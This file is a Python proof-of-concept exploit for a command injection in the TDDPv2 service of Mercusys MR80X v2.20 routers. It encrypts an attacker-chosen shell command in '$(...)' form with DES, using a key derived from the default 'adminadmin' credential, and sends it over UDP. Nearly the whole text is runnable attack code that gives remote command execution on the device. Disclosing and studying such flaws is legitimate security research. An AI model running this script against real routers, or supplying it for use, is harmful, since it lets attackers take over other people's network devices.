#!/usr/bin/env python3
"""PoC for Mercusys MR80X v2.20 TDDPv2 command injection (setProductVer / setProductName).

Usage: poc.py <router-ip> <port> <command> [subtype_hex]
Example: poc.py 192.168.1.1 1040 "id > /tmp/tddp_pwned"
"""
#!/usr/bin/env python3
from pwn import remote, p32
from Cryptodome.Cipher import DES
import hashlib, sys

ip, port, cmd = sys.argv[1], int(sys.argv[2]), sys.argv[3]
payload = ("'$(%s)'" % cmd).encode().ljust(64, b"\0")[:64]
key = hashlib.md5(b"adminadmin").digest()[:8]

hdr = bytearray(0x1c)
hdr[0], hdr[1], hdr[10] = 0x02, 0x03, 0x54          # setProductVer; 0x52 = setProductName
hdr[4:8] = p32(len(payload), endian="big")
hdr[12:28] = hashlib.md5(bytes(hdr) + payload).digest()
ct = b"".join(DES.new(key, DES.MODE_ECB).encrypt(payload[i:i+8]) for i in range(0, 64, 8))

tube = remote(ip, port, typ="udp")
tube.send(bytes(hdr) + ct)
print(tube.recv(4096).hex())
tube.close()
